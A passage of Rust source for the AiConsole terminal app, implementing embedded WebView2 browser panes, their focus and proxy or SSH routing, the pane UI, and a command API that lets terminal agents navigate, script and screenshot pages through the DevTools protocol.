        self.list.iter_mut().find(|browser| browser.id == id)
    }

    /// Close a browser pane's page. If it had the keys, the window takes them back.
    pub fn close(&mut self, id: u64) {
        let had_keys = self.get(id).is_some_and(Browser::has_keys);
        self.list.retain(|browser| browser.id != id);
        if had_keys && let Some(window) = self.window {
            let _ = unsafe { SetFocus(Some(window)) };
        }
    }

    /// Before each draw: hide every page not in `shown` (the panes drawn, when nothing covers
    /// them), and move the keys between the pages and the app when the focused pane changed.
    pub fn before_draw(&mut self, window: &Window, shown: &[u64], focused: Option<u64>) {
        self.window = self.window.or_else(|| window_handle(window));
        self.shown = shown.to_vec();
        self.holes.borrow_mut().clear();

        for browser in &self.list {
            if !shown.contains(&browser.id) {
                place(&browser.page, None);
            }
        }

        // The focused browser pane's page wants the keys, unless its address is being typed.
        let wanted = focused
            .and_then(|id| self.get(id))
            .filter(|browser| browser.typing.is_none() && shown.contains(&browser.id))
            .map(|browser| browser.id);
        let now = (focused, wanted.is_some());
        if self.had_keys != Some(now) {
            self.had_keys = Some(now);
            if let Some(browser) = wanted.and_then(|id| self.get(id)) {
                browser.focus_page();
            }
        }

        // Any other page that still has them gives them back to the window.
        let stray = self
            .list
            .iter()
            .any(|b| b.has_keys() && Some(b.id) != wanted);
        if stray && let Some(window) = self.window {
            let _ = unsafe { SetFocus(Some(window)) };
        }
    }

    /// The panel's background, painted around the pages drawn in this frame.
    pub fn background(&self) -> impl IntoElement {
        let holes = self.holes.clone();
        canvas(
            |_, _, _| {},
            move |bounds, _, window, _| {
                for part in fill_around(rect_of(bounds), &holes.borrow()) {
                    let bounds = Bounds::new(
                        gpui::point(px(part.x), px(part.y)),
                        gpui::size(px(part.w), px(part.h)),
                    );
                    window.paint_quad(fill(bounds, gpui::rgb(config::background())));
                }
            },
        )
        .absolute()
        .size_full()
    }
}

// 20.6 The pane

impl AiConsole {
    /// The "+ Browser" button or `aiconsole browser open`: a browser split to the right of
    /// `beside`'s pane (or tiled in the workspace on screen), with the address bar ready for
    /// typing when there is no `url`. After `opening_tab` is set it is a new tab of that
    /// pane instead. Its workspace keeps the keys on it. Returns the new browser's id.
    pub(crate) fn open_browser(&mut self, beside: Option<u64>, url: &str) -> Result<u64, String> {
        let tab_of = self.opening_tab.take();
        let window = self.web.window.ok_or("the window is not ready yet")?;
        let holds = |w: &super::Workspace| beside.is_some_and(|pane| w.chats().contains(&pane));
        let index = self
            .workspaces
            .iter()
            .position(holds)
            .unwrap_or(self.active);
        if tab_of.is_none() && self.workspaces[index].panes().len() >= MAX_CHATS {
            return Err(format!("this workspace already has {MAX_CHATS} panes"));
        }

        let id = self.next_id;
        self.next_id += 1;
        let (via, folder) = self.route_for(index)?;
        let news = self.web.news.clone();
        let browser = Browser::open(
            id,
            window,
            url,
            &folder,
            news,
            self.web.history.clone(),
            via,
        );
        self.web.list.push(browser);

        // `beside` may be a hidden tab: its pane is named by the tab it shows.
        let (w, h) = self.area;
        let workspace = &mut self.workspaces[index];
        let target = beside.and_then(|pane| workspace.shown_of(pane));
        match (tab_of, target) {
            (Some(pane), _) => workspace.add_tab(pane, id, usize::MAX),
            (None, Some(target)) => workspace.split_at(target, id, true, false),
            (None, None) => workspace.tile(id, w, h),
        }
        if index == self.active {
            self.focused = Some(id);
        } else {
            workspace.focused = Some(id);
        }
        Ok(id)
    }

    /// How a new page in workspace `index` reaches the web, and the folder for its cookies.
    /// In an SSH workspace it goes through that host (an ssh tunnel to it, as cmux does with
    /// its relay); else through the proxy setting; else directly.
    fn route_for(&mut self, index: usize) -> Result<(Routed, std::path::PathBuf), String> {
        let set = crate::settings::browser();
        let direct = settings_folder().join("webview");
        let remote = self.workspaces[index]
            .remote
            .clone()
            .filter(|_| set.via_ssh);

        if let Some(remote) = remote {
            let (tunnel, port) = start_tunnel(&remote)?;
            let folder = settings_folder().join(format!("webview-ssh-{port}"));
            let tunnel = Tunnel {
                child: tunnel,
                folder: folder.clone(),
            };
            let label = format!("via {}", remote.target);
            let server = format!("socks5://127.0.0.1:{port}");
            return Ok((
                Some((
                    Via {
                        server,
                        label,
                        loopback: true,
                    },
                    Some(tunnel),
                )),
                folder,
            ));
        }
        if let Some(proxy) = set.proxy {
            // A page engine takes one proxy per cookie folder, so each proxy has its own.
            let tag: String = proxy.chars().filter(char::is_ascii_alphanumeric).collect();
            let folder = settings_folder().join(format!("webview-{tag}"));
            let via = Via {
                server: proxy,
                label: "via proxy".into(),
                loopback: false,
            };
            return Ok((Some((via, None)), folder));
        }
        Ok((None, direct))
    }

    /// Ctrl+Shift+L, cmux's Open browser: a browser as a new tab of the focused pane. With
    /// no pane on screen it opens one.
    pub(crate) fn open_browser_tab(&mut self, url: &str) -> Result<u64, String> {
        self.opening_tab = self.focused_pane();
        self.open_browser(None, url)
    }

    /// Ctrl+click on a link in the terminal `from`: as cmux does by default, it opens in the
    /// browser already in that workspace (shown, if its tab was hidden), or in a new one split
    /// beside `from`, which gets the keys.
    pub(crate) fn open_url(&mut self, from: u64, url: &str) -> Result<u64, String> {
        // The settings can send a link to the system browser: all terminal links, or some.
        if !crate::settings::browser().link_opens_here(url) {
            crate::links::open_link(url);
            return Ok(from);
        }
        let workspace = self.workspaces.iter().find(|w| w.chats().contains(&from));
        let tabs = workspace.map(super::Workspace::chats).unwrap_or_default();
        let Some(id) = tabs.into_iter().find(|&id| self.web.get(id).is_some()) else {
            return self.open_browser(Some(from), url);
        };

        if let Some(browser) = self.web.get_mut(id) {
            browser.typing = None;
            browser.navigate(url);
        }
        self.focus_chat(id);
        Ok(id)
    }

    /// News from a page (see `News`).
    fn browser_news(&mut self, news: News, cx: &mut Context<Self>) {
        match news {
            News::Changed => {}
            News::Clicked(id) => {
                if let Some(browser) = self.web.get_mut(id) {
                    browser.typing = None;
                }
                if self.focused != Some(id) {
                    self.focus_chat(id);
                }
            }
            News::Key(keystroke) => self.key_down(&keystroke, cx),
            // The test rig shares the clipboard with the owner's session, so it never writes it.
            News::Grabbed(text) => {
                if !crate::links::on_rig() {
                    cx.write_to_clipboard(ClipboardItem::new_string(text));
                }
            }
        }
    }

    /// A key while a browser pane has the keys but its page doesn't: the address bar's
    /// typing, or the pane's own keys. Says whether the key was a browser pane's.
    pub(crate) fn browser_key(&mut self, keystroke: &Keystroke, cx: &mut Context<Self>) -> bool {
        let paste = keystroke.modifiers.control && keystroke.key == "v";
        let paste = paste
            .then(|| cx.read_from_clipboard().and_then(|item| item.text()))
            .flatten();
        let history = self.web.history.clone();
        let Some(browser) = self.focused.and_then(|id| self.web.get_mut(id)) else {
            return false;
        };

        if let Some(typed) = &mut browser.typing {
            // Tab takes the address the history suggests for what is typed.
            if keystroke.key == "tab" {
                if let Some(address) = browsercfg::suggest(&history.borrow(), typed) {
                    *typed = address;
                }
                return true;
            }
            match type_address(typed, keystroke, paste) {
                Typed::Typing => {}
                Typed::Dropped => browser.typing = None,
                Typed::Done => {
                    if let Some(url) = address_for(typed) {
                        browser.navigate(&url);
                    }
                    browser.typing = None;
                }
            }
            return true;
        }

        if let Some(key) = page_key_for(keystroke) {
            self.browser_page_key(key);
        }
        true
    }

    /// A browser pane's own key, or its palette row: on the focused browser, if one is.
    pub(crate) fn browser_page_key(&mut self, key: PageKey) {
        // Grab mode, like cmux's, also finds the one browser when a terminal has the keys.
        let only = (self.web.list.len() == 1).then(|| self.web.list[0].id);
        let focused = self.focused.filter(|&id| self.web.get(id).is_some());
        let target = focused.or(only.filter(|_| key == PageKey::Grab));
        let Some(browser) = target.and_then(|id| self.web.get_mut(id)) else {
            return;
        };
        match key {
            PageKey::Address => browser.typing = Some(String::new()),
            PageKey::Back => browser.back(),
            PageKey::Forward => browser.forward(),
            PageKey::Reload => browser.reload(),
            PageKey::DevTools => browser.devtools(),
            PageKey::ZoomIn => browser.zoom_by("in"),
            PageKey::ZoomOut => browser.zoom_by("out"),
            PageKey::ZoomReset => browser.zoom_by("reset"),
            PageKey::HardReload => browser.hard_reload(),
            PageKey::FocusMode => {
                browser.focus_mode(None);
            }
            PageKey::Design => {
                browser.design_mode(None);
            }
            PageKey::Grab => {
                browser.grab_mode(None);
            }
        }
    }

    /// The font zoom keys zoom a browser pane's page when one has the keys, as cmux's do.
    /// Says whether one did.
    pub(crate) fn browser_zoom(&mut self, key: PageKey) -> bool {
        let in_browser = self.focused.is_some_and(|id| self.web.get(id).is_some());
        if in_browser {
            self.browser_page_key(key);
        }
        in_browser
    }

    /// A browser pane's box: back (‹), forward (›), reload (⟳), the address, a new tab (+),
    /// DevTools ({ }), zoom (⤢) and close (×) on top, the page below. Clicking the address
    /// types a new one. A pane with more tabs shows them above, as a terminal's pane does.
    pub(crate) fn browser_box(
        &self,
        browser: &Browser,
        place: Rect,
        cx: &mut Context<Self>,
    ) -> Stateful<Div> {
        let id = browser.id;
        let look = crate::settings::panes();
        let border = if self.focused == Some(id) {
            look.active_border.unwrap_or(0x388bfd)
        } else {
            look.border.unwrap_or(0x30363d)
        };

        // Each sign acts on this pane, so the keys go to it first.
        let sign = |name: &'static str, sign: &'static str, act: fn(&Browser)| {
            icon((name, id as usize), sign, TEXT).on_click(cx.listener(
                move |console: &mut Self, _, window, cx| {
                    console.focus_chat(id);
                    if let Some(browser) = console.web.get(id) {
                        act(browser);
                    }
                    window.focus(&console.focus);
                    cx.stop_propagation();
                    cx.notify();
                },
            ))
        };
        let back = sign("back", "‹", Browser::back);
        let forward = sign("forward", "›", Browser::forward);
        let reload = sign("reload", "⟳", Browser::reload);
        let devtools = sign("devtools", "{ }", Browser::devtools);
        let modes = Some(browser.modes()).filter(|modes| !modes.is_empty());
        let via = browser.via.clone();

        let zoom = icon(("zoom", id as usize), "⤢", TEXT).on_click(cx.listener(
            move |console, _, window, cx| {
                console.focus_chat(id);
                console.toggle_zoom();
                window.focus(&console.focus);
                cx.stop_propagation();
                cx.notify();
            },
        ));
        let close = icon(("close", id as usize), "×", CLOSE_HOVER).on_click(cx.listener(
            move |console, _, window, cx| {
                console.close_chat(id, cx);
                window.focus(&console.focus);
                cx.stop_propagation();
                cx.notify();
            },
        ));

        let header = div()
            .h(px(HEADER))
            .flex()
            .items_center()
            .gap_1()
            .border_b_1()
            .border_color(rgb(0x30363d))
            .text_color(rgb(0x8b949e))
            .on_mouse_down(
                MouseButton::Right,
                Self::right_click(crate::menu::Target::Pane(id), cx),
            )
            .child(back)
            .child(forward)
            .child(reload)
            .child(self.address_bar(browser, place.w, cx))
            .children(via.map(|via| div().text_xs().text_color(rgb(0x58a6ff)).child(via)))
            .children(modes.map(|modes| div().text_xs().text_color(rgb(0xd29922)).child(modes)))
            .child(self.new_tab_icon(id, cx))
            .child(devtools)
            .child(zoom)
            .child(close);

        // A hidden tab bar (see panes.rs) shows no strip here, since a page has no name line.
        let tabs = self.workspaces[self.active].tabs_of(id).len() > 1;
        let tabs = tabs && crate::settings::panes().tab_bar != crate::panes::TabBar::Hidden;
        let strip = tabs.then(|| {
            let strip = self.pane_title(id, place.w, String::new(), 0., cx);
            let line = div().h(px(HEADER)).flex().items_center().border_b_1();
            line.border_color(rgb(0x30363d)).child(strip)
        });

        div()
            .id(("box", id as usize))
            .absolute()
            .left(px(place.x))
            .top(px(place.y))
            .w(px(place.w))
            .h(px(place.h))
            .flex()
            .flex_col()
            .p_2()
            .border_1()
            .border_color(rgb(border))
            .rounded_md()
            .overflow_hidden()
            .children(strip)
            .child(header)
            .child(self.page_view(browser))
            .children(cx.has_active_drag().then(|| self.drop_zones(id, cx)))
            .on_click(cx.listener(move |console, _, window, cx| {
                console.focused = Some(id);
                window.focus(&console.focus);
                cx.notify();
            }))
    }

    /// A browser's row in the sidebar: a globe, its title and its address. In the narrow
    /// sidebar, just the globe.
    pub(crate) fn browser_row(&self, browser: &Browser, open: bool, cx: &gpui::App) -> Div {
        let focused = self.focused == Some(browser.id);
        let row = div()
            .rounded_md()
            .bg(rgb(row_background(focused)))
            .text_color(rgb(0xe6edf3));
        if !open {
            return row.flex().justify_center().py_2().child("◎");
        }

        // The name and the address each end in "…" when the row is too narrow for them.
        let room = crate::row_name_width();
        let label = crate::ellipsized(&browser.label(), gpui::px(room), crate::UI, cx);
        let name = div().flex().gap_2().child("◎").child(label);
        let address = crate::ellipsized(&browser.url(), gpui::px(room), (crate::UI.0, 14.), cx);
        let url = div().text_sm().text_color(rgb(0x8b949e)).child(address);
        row.flex().flex_col().p_2().child(name).child(url)
    }

    /// The address: what is typed in a blue frame while typing (the old address faint until
    /// the first key), else the page's address. A click starts typing.
    fn address_bar(&self, browser: &Browser, pane_w: f32, cx: &mut Context<Self>) -> Stateful<Div> {
        let id = browser.id;
        let url = browser.url();
        let mut hint = None;
        let (words, color, frame) = match &browser.typing {
            Some(typed) if typed.is_empty() => (url, 0x484f58, 0x388bfd),
            Some(typed) => {
                hint = browsercfg::suggest(&self.web.history.borrow(), typed);
                // Seven signs and the box's edges take the rest of the top line; what is typed
                // shows its end behind a "…" when it is longer than what is left.
                let room = (pane_w - 16. - 2. - 7. * 22. - 16.).max(40.);
                let shown = format!("{typed}▏");
                let fitted = crate::sidebar::tail_fit(&shown, gpui::px(room), crate::MONO, cx);
                (fitted, TEXT, 0x388bfd)
            }
            None => match browser.page.borrow().notice.clone() {
                Some(notice) => (notice, 0xd29922, 0x30363d),
                None => (url, TEXT, 0x30363d),
            },
        };
        let hint = hint.map(|hint| {
            div()
                .ml_2()
                .text_color(rgb(0x484f58))
                .child(format!("Tab: {hint}"))
        });

        div()
            .id(("address", id as usize))
            .flex()
            .flex_1()
            .mx_1()
            .px_2()
            .truncate()
            .rounded_md()
            .border_1()
            .border_color(rgb(frame))
            .text_color(rgb(color))
            .cursor_text()
            .child(words)
            .children(hint)
            .on_mouse_down(
                MouseButton::Left,
                cx.listener(move |console, _, window, cx| {
                    console.focus_chat(id);
                    if let Some(browser) = console.web.get_mut(id) {
                        browser.typing = Some(String::new());
                    }
                    window.focus(&console.focus);
                    cx.stop_propagation();
                    cx.notify();
                }),
            )
    }

    /// The page's part of the box. The invisible canvas puts the page exactly where it is
    /// laid out, every frame, and marks the hole the background leaves for it. A page that
    /// is covered stays hidden, though its box is drawn.
    fn page_view(&self, browser: &Browser) -> Div {
        let shown = self.web.shown.contains(&browser.id);
        let page = browser.page.clone();
        let holes = self.web.holes.clone();
        let words = {
            let page = page.borrow();
            match (&page.problem, &page.ready) {
                (Some(problem), _) => format!("The browser could not start: {problem}"),
                (None, None) => "Starting the browser…".to_string(),
                (None, Some(_)) => String::new(),
            }
        };

        let spot = canvas(
            move |bounds, window, _| {
                if !shown || page.borrow().ready.is_none() {
                    return;
                }
                let spot = rect_of(bounds);
                holes.borrow_mut().push(spot);
                place(&page, Some(physical(spot, window.scale_factor())));
            },
            |_, _, _, _| {},
        );

        // The canvas comes first: an absolute child sits where it would be in the flow.
        div()
            .relative()
            .flex_1()
            .text_color(rgb(0x8b949e))
            .child(spot.absolute().top_0().left_0().size_full())
            .child(div().pt_2().child(words))
    }
}

// 20.7 The browser API
//
// cmux's browser commands (its names, from its docs), so an agent in a terminal pane can drive
// a page: `aiconsole browser click "#go"`. Most run JavaScript in the page through DevTools'
// own protocol, which waits for promises, so the page answers later: the request keeps its
// reply (`Later`) until the page does, or until its deadline.

/// A reply that comes after the window thread has moved on: the request's id and its line.
pub struct Later {
    pub id: Value,
    pub reply: std::sync::mpsc::Sender<String>,
}

impl Later {
    fn send(self, result: Result<Value, String>) {
        let line = match result {
            Ok(result) => super::cli::success(&self.id, result),
            Err(message) => super::cli::failure(&self.id, &message),
        };
        let _ = self.reply.send(line);
    }
}

/// A reply shared by whatever answers first: the page, or the deadline.
type Shared = Rc<RefCell<Option<Later>>>;

fn answer_once(shared: &Shared, result: Result<Value, String>) {
    let later = shared.borrow_mut().take();
    if let Some(later) = later {
        later.send(result);
    }
}

/// How long a page gets to answer, unless the request says, and the most it may ask for.
const PAGE_WAIT_MS: u64 = 20_000;
const MOST_WAIT_MS: u64 = 55_000;

/// Which browser a request means: the one asked for; else the focused one, if it is in `home`
/// (the caller's workspace, or the one on screen); else the newest in `home`; else the newest.
/// `browsers` is each browser's id and workspace, oldest first.
fn pick_browser(
    browsers: &[(u64, Option<usize>)],
    asked: Option<u64>,
    focused: Option<u64>,
    home: usize,
) -> Result<u64, String> {
    if let Some(asked) = asked {
        let known = browsers.iter().any(|&(id, _)| id == asked);
        return known
            .then_some(asked)
            .ok_or_else(|| format!("no browser pane {asked}"));
    }
    let here: Vec<u64> = browsers
        .iter()
        .filter(|&&(_, workspace)| workspace == Some(home))
        .map(|&(id, _)| id)
        .collect();

    let focused_here = focused.filter(|id| here.contains(id));
    let newest_here = here.last().copied();
    let newest = browsers.last().map(|&(id, _)| id);

    let none = "no browser pane is open; start one with `aiconsole browser open <url>`";
    focused_here
        .or(newest_here)
        .or(newest)
        .ok_or_else(|| none.to_string())
}

/// A number a request gives as a number or as text.
fn number(params: &Value, name: &str) -> Option<u64> {
    let value = params.get(name)?;
    value
        .as_u64()
        .or_else(|| value.as_str()?.trim().parse().ok())
}

fn text<'a>(params: &'a Value, name: &str) -> Option<&'a str> {
    params.get(name).and_then(Value::as_str)
}

impl AiConsole {
    /// Run one `browser.*` request. Ones the page must answer take `later` and reply through
    /// it; the rest answer straight away.
    pub(crate) fn browser_method(
        &mut self,
        name: &str,
        params: &Value,
        later: &mut Option<Later>,
        cx: &mut Context<Self>,
    ) -> Result<Value, String> {
        // The pane that asked, from its AICONSOLE_CHAT: a new browser goes beside it.
        let caller = number(params, "caller").filter(|&id| self.pane_exists(id));

        match name {
            "open" | "open_split" => {
                let url = text(params, "url")
                    .and_then(address_for)
                    .unwrap_or_default();
                let id = self.open_browser(caller.or(self.focused), &url)?;
                if url.is_empty() {
                    return Ok(json!({ "surface": id }));
                }

                // With an address, the answer waits for the page to load.
                let shared = self.reply_later(later, PAGE_WAIT_MS, cx)?;
                let browser = self.web.get(id).ok_or("the browser closed")?;
                browser.page.borrow_mut().on_load.push(shared);
                Ok(Value::Null)
            }

            "identify" => Ok(self.browser_list()),

            _ => {
                let id = self.browser_target(params, caller)?;
                self.browser_act(id, name, params, later, cx)
            }
        }
    }

    /// Every browser pane, for `browser identify`.
    fn browser_list(&self) -> Value {
        let rows = self.web.list.iter().map(|browser| {
            let workspace = self
                .workspaces
                .iter()
                .find(|w| w.chats().contains(&browser.id));
            json!({
                "surface": browser.id,
                "url": browser.url(),
                "title": browser.title(),
                "workspace": workspace.map(|w| w.id),
                "focused": self.focused == Some(browser.id),
                "webview_focused": browser.has_keys(),
            })
        });
        Value::Array(rows.collect())
    }

    fn pane_exists(&self, id: u64) -> bool {
        self.workspaces
            .iter()
            .any(|workspace| workspace.chats().contains(&id))
    }

    /// The browser a request is about (see pick_browser).
    fn browser_target(&self, params: &Value, caller: Option<u64>) -> Result<u64, String> {
        let workspace_of = |id: u64| self.workspaces.iter().position(|w| w.chats().contains(&id));
        let browsers: Vec<_> = self
            .web
            .list
            .iter()
            .map(|browser| (browser.id, workspace_of(browser.id)))
            .collect();
        let home = caller.and_then(workspace_of).unwrap_or(self.active);
        pick_browser(&browsers, number(params, "surface"), self.focused, home)
    }

    /// Keep the request's reply for the page to send, with a deadline after which it
    /// answers that the page did not.
    fn reply_later(
        &mut self,
        later: &mut Option<Later>,
        wait_ms: u64,
        cx: &mut Context<Self>,
    ) -> Result<Shared, String> {
        let later = later.take().ok_or("this request can't wait for the page")?;
        let shared: Shared = Rc::new(RefCell::new(Some(later)));

        let deadline = shared.clone();
        cx.spawn(async move |_, cx| {
            let wait = std::time::Duration::from_millis(wait_ms + 2_000);
            cx.background_executor().timer(wait).await;
            let why = format!("the page did not answer within {} s", wait_ms / 1000);
            answer_once(&deadline, Err(why));
        })
        .detach();
        Ok(shared)
    }

    /// The commands on one browser pane.
    fn browser_act(
        &mut self,
        id: u64,
        name: &str,
        params: &Value,
        later: &mut Option<Later>,
        cx: &mut Context<Self>,
    ) -> Result<Value, String> {
        let wait_ms = number(params, "timeout_ms")
            .unwrap_or(PAGE_WAIT_MS)
            .min(MOST_WAIT_MS);
        let browser = self.web.get(id).ok_or("the browser closed")?;

        // Answers the app already has.
        match name {
            _ if needs_a_page(name, &browser.url()) => {
                return Err("no page is open in this pane".into());
            }
            "url" => return Ok(json!({ "url": browser.url() })),
            "is_webview_focused" => return Ok(json!({ "focused": browser.has_keys() })),
            "console" | "errors" => {
                let mut page = browser.page.borrow_mut();
                let kept = if name == "console" {
                    &mut page.console
                } else {
                    &mut page.errors
                };
                if text(params, "action") == Some("clear") {
                    kept.clear();
                }
                return Ok(Value::Array(kept.clone()));
            }
            "get" if text(params, "what") == Some("url") => return Ok(json!(browser.url())),
            "get" if text(params, "what") == Some("title") => return Ok(json!(browser.title())),
            "devtools" => {
                browser.devtools();
                return Ok(json!({}));
            }
            "focus_mode" | "design" | "react_grab" => {
                if name == "react_grab" && text(params, "how") == Some("last") {
                    return Ok(json!({ "text": browser.page.borrow().last_grab.clone() }));
                }
                let on = match text(params, "how").unwrap_or("toggle") {
                    "on" => Some(true),
                    "off" => Some(false),
                    "toggle" => None,
                    other => return Err(format!("{name} how? on, off or toggle, not {other}")),
                };
                let now = match name {
                    "focus_mode" => browser.focus_mode(on),
                    "design" => browser.design_mode(on),
                    _ => browser.grab_mode(on),
                };
                return Ok(json!({ "on": now }));
            }
            "import" if text(params, "what") == Some("history") => {
                let file = text(params, "file").ok_or("import from which file?")?;
                let text = std::fs::read_to_string(file).map_err(|err| format!("{file}: {err}"))?;
                let found = browsercfg::parse_bookmarks(&text);
                let mut history = self.web.history.borrow_mut();
                for (url, title) in &found {
                    browsercfg::visit(&mut history, url, title, 1);
                }
                browsercfg::save_history(&history_file(), &history);
                return Ok(json!({ "imported": found.len() }));
            }
            "focus_webview" => {
                self.focus_chat(id);
                if let Some(browser) = self.web.get_mut(id) {
                    browser.typing = None;
                    browser.focus_page();
                }
                return Ok(json!({}));
            }
            _ => {}
        }

        // Everything else needs the page.
        let shared = self.reply_later(later, wait_ms, cx)?;
        let browser = self.web.get(id).ok_or("the browser closed")?;
        let call = with_op(params, name);
        let refused = |shared: &Shared, why: &str| answer_once(shared, Err(why.to_string()));

        match name {
            // A navigation answers when the page has loaded.
            "navigate" | "back" | "forward" | "reload" => {
                let url = text(params, "url").and_then(address_for);
                if name == "navigate" && url.is_none() {
                    refused(&shared, "navigate where? give a URL");
                    return Ok(Value::Null);
                }
                if url.is_some() {
                    browser.page.borrow_mut().loading = true;
                }
                browser.page.borrow_mut().on_load.push(shared.clone());
                browser.when_ready(move |ready| {
                    let gone = ready.map_err(str::to_string);
                    let started = gone.and_then(|ready| go(ready, name_of(&call), url.as_deref()));
                    if let Err(why) = started {
                        refused(&shared, &why);
                    }
                });
            }

            // A page still loading answers when it is done; else the helper checks.
            "wait" if text(params, "load_state").is_some() && browser.page.borrow().loading => {
                browser.page.borrow_mut().on_load.push(shared);
            }

            "import" => {
                let what = text(params, "what").unwrap_or_default();
                let file = text(params, "file").unwrap_or_default().to_string();
                if what != "cookies" || file.is_empty() {
                    refused(
                        &shared,
                        "import what? `import cookies FILE` or `import history FILE`",
                    );
                    return Ok(Value::Null);
                }
                let read = std::fs::read_to_string(&file).map_err(|err| format!("{file}: {err}"));
                browser.when_ready(move |ready| match (ready, read) {
                    (Ok(ready), Ok(text)) => import_cookies(ready, &text, shared),
                    (Err(why), _) => refused(&shared, why),
                    (_, Err(why)) => refused(&shared, &why),
                });
            }

            "upload" => {
                let listed = params["files"].as_array().cloned().unwrap_or_default();
                let files: Vec<String> = listed
                    .iter()
                    .filter_map(|f| f.as_str().map(String::from))
                    .collect();
                if let Some(missing) = files.iter().find(|file| !Path::new(file).is_file()) {
                    refused(&shared, &format!("{missing} is not a file"));
                    return Ok(Value::Null);
                }
                if files.is_empty() {
                    refused(&shared, "upload which files? `upload SELECTOR FILE...`");
                    return Ok(Value::Null);
                }
                browser.when_ready(move |ready| match ready {
                    Ok(ready) => upload(ready, &call, files, shared),
                    Err(why) => refused(&shared, why),
                });
            }

            "zoom" => browser.when_ready(move |ready| {
                let zoomed = ready
                    .map_err(str::to_string)
                    .and_then(|ready| zoom(ready, &call));
                answer_once(&shared, zoomed);
            }),

            "eval" => {
                let script = text(params, "script").unwrap_or_default().to_string();
                browser.when_ready(move |ready| match ready {
                    Ok(ready) => evaluate(ready, script, move |value| answer_once(&shared, value)),
                    Err(why) => refused(&shared, why),
                });
            }

            "addinitscript" => {
                let script = HSTRING::from(text(params, "text").unwrap_or_default());
                browser.when_ready(move |ready| {
                    let added = ready.map_err(str::to_string).and_then(|ready| {
                        let webview = &ready.webview;
                        let added =
                            unsafe { webview.AddScriptToExecuteOnDocumentCreated(&script, None) };
                        added.map(|_| json!({})).map_err(|err| err.message())
                    });
                    answer_once(&shared, added);
                });
            }

            "press" | "keydown" | "keyup" => browser.when_ready(move |ready| match ready {
                Ok(ready) => press(ready, &call, shared),
                Err(why) => refused(&shared, why),
            }),

            "type" => browser.when_ready(move |ready| match ready {
                Ok(ready) => type_text(ready, call, shared),
                Err(why) => refused(&shared, why),
            }),

            "screenshot" => {
                let folder = std::env::temp_dir();
                let out = text(params, "out").map(std::path::PathBuf::from);
                let out = out.unwrap_or_else(|| folder.join(format!("aiconsole-{id}.png")));
                browser.when_ready(move |ready| match ready {
                    Ok(ready) => screenshot(ready, out, shared),
                    Err(why) => refused(&shared, why),
                });
            }

            // The rest are the page helper's own (see AGENT_SCRIPT).
            _ => browser.when_ready(move |ready| match ready {
                Ok(ready) => run_agent(ready, &call, move |value| answer_once(&shared, value)),
                Err(why) => refused(&shared, why),
            }),
        }
        Ok(Value::Null)
    }
}

/// Commands that act on the page shown, which a pane that has not been taken anywhere lacks.
/// WebView2 answers them with a Windows error instead of saying so.
fn needs_a_page(name: &str, url: &str) -> bool {
    matches!(name, "reload" | "addinitscript") && matches!(url, "" | "about:blank")
}

/// The request's params with the command's name added, for the page helper.
fn with_op(params: &Value, name: &str) -> Value {
    let mut call = if params.is_object() {
        params.clone()
    } else {
        json!({})
    };
    call["op"] = json!(name);
    call
}

fn name_of(call: &Value) -> &str {
    call["op"].as_str().unwrap_or_default()
}

/// Start a navigation. Back and forward with nowhere to go say so instead of waiting.
fn go(ready: &Ready, name: &str, url: Option<&str>) -> Result<(), String> {
    let webview = &ready.webview;
    let mut can = windows::core::BOOL::default();
    let started = unsafe {
        match name {
            "navigate" => webview.Navigate(&HSTRING::from(url.unwrap_or_default())),
            "back" => {
                webview.CanGoBack(&mut can).map_err(|err| err.message())?;
                if !can.as_bool() {
                    return Err("there is no page to go back to".into());
                }
                webview.GoBack()
            }
            "forward" => {
                webview
                    .CanGoForward(&mut can)
                    .map_err(|err| err.message())?;
                if !can.as_bool() {
                    return Err("there is no page to go forward to".into());
                }
                webview.GoForward()
            }
            _ => webview.Reload(),
        }
    };
    started.map_err(|err| err.message())
}

/// `zoom in`, `zoom out` or `zoom reset`: the page's size, as Ctrl and + do in Edge.
fn zoom(ready: &Ready, call: &Value) -> Result<Value, String> {
    let mut factor = 1.0;
    unsafe { ready.controller.ZoomFactor(&mut factor) }.map_err(|err| err.message())?;

    let factor = match call["how"].as_str().unwrap_or("reset") {
        "in" => (factor * 1.1).min(5.),
        "out" => (factor / 1.1).max(0.25),
        "reset" => 1.,
        other => return Err(format!("zoom how? in, out or reset, not {other}")),
    };
    unsafe { ready.controller.SetZoomFactor(factor) }.map_err(|err| err.message())?;
    Ok(json!({ "zoom": factor }))
}

/// Call a DevTools protocol method on the page; `done` gets its JSON answer. If the call
/// can't even start, the handler never runs and the request's deadline answers.
fn cdp(
    ready: &Ready,
    method: &str,
    params: &Value,
    done: impl FnOnce(Result<Value, String>) + 'static,
) {
    let handler =
        CallDevToolsProtocolMethodCompletedHandler::create(Box::new(move |result, json| {
            let answer = match result {
                Ok(()) => serde_json::from_str(&json).map_err(|err| err.to_string()),
                Err(err) if json.is_empty() => Err(err.message()),
                Err(_) => Err(json),
            };
            done(answer);
            Ok(())
        }));
    let (method, params) = (HSTRING::from(method), HSTRING::from(params.to_string()));
    let _ = unsafe {
        ready
            .webview
            .CallDevToolsProtocolMethod(&method, &params, &handler)
    };
}

/// Run JavaScript in the page and wait for it, promises too. A throw becomes the error.
fn evaluate(ready: &Ready, script: String, done: impl FnOnce(Result<Value, String>) + 'static) {
    let params = json!({
        "expression": script,
        "awaitPromise": true,
        "returnByValue": true,
        "userGesture": true,
    });
    cdp(ready, "Runtime.evaluate", &params, move |answer| {
        done(answer.and_then(evaluated))
    });
}

/// What Runtime.evaluate answered: the value, or the first line of what was thrown.
fn evaluated(answer: Value) -> Result<Value, String> {
    if let Some(details) = answer.get("exceptionDetails") {
        let description = details["exception"]["description"].as_str();
        let thrown = description
            .or(details["text"].as_str())
            .unwrap_or("the script threw");
        let first = thrown.lines().next().unwrap_or(thrown);
        return Err(first.trim_start_matches("Error: ").to_string());
    }
    Ok(answer["result"]
        .get("value")
        .cloned()
        .unwrap_or(Value::Null))
}

/// Run one of the page helper's commands (see AGENT_SCRIPT) with `call` as its input.
fn run_agent(ready: &Ready, call: &Value, done: impl FnOnce(Result<Value, String>) + 'static) {
    let script = format!("({AGENT_SCRIPT})({call})");
    evaluate(ready, script, done);
}

/// Typed text goes in as if typed: the element gets the keys, then the text, then the
/// snapshot if one was asked for.
fn type_text(ready: &Ready, call: Value, shared: Shared) {
    let mut focus = call.clone();
    focus["op"] = json!("focus");
    focus["snapshot_after"] = json!(false);
    let ready = ready.clone();

    run_agent(&ready.clone(), &focus, move |focused| {
        if let Err(why) = focused {
            return answer_once(&shared, Err(why));
        }
        let insert = json!({ "text": call["text"].as_str().unwrap_or_default() });

        cdp(
            &ready.clone(),
            "Input.insertText",
